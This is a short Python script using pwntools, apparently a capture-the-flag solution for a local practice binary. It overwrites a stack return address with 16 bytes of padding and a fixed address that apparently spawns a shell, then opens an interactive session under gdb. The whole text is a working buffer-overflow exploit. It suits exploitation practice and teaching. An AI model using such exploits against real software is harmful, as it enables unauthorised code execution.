from pwn import *
context(arch='amd64', os='linux', log_level='debug')
r = process('./ret')
offset = 0x8 + 0x8
shell_addr = 0x4011E2
payload = b'a'*offset + p64(shell_addr)
gdb.attach(r)
r.sendline(payload)
r.interactive()